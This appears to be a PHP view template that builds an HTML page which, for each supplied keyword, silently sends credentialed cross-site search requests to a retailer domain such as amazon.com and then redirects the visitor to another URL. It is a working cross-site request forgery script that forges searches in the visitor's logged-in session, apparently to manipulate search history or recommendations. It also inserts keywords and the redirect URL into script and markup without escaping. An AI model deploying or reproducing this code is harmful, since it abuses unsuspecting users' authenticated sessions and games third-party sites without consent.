<?php

// The data passed from the controller
$keywords = $keywords;   // Array of keywords
$domain = $domain;       // Domain (e.g., amazon.com)
$finalUrl = $finalUrl;   // The final URL to redirect to

// Start the HTML document
echo "<html><head>";

// Loop over the keywords and generate the script tags for them
foreach ($keywords as $keyword) {
    $encodedKeyword = urlencode($keyword);
    echo "<script>
        // Sending the request for keyword: $keyword
        fetch('https://www.$domain/s/query?k=$encodedKeyword', {credentials: 'include', mode: 'no-cors'})
            .then(response => {
                console.log('Request sent for keyword: $encodedKeyword');
            })
            .catch(error => console.error('Request failed for keyword: $encodedKeyword', error));
    </script>";
}

// Include a meta tag to redirect to the final URL after a short delay
echo "<meta http-equiv='refresh' content='1;url=$finalUrl' />";

// Close the HTML document
echo "</head><body></body></html>";

?>
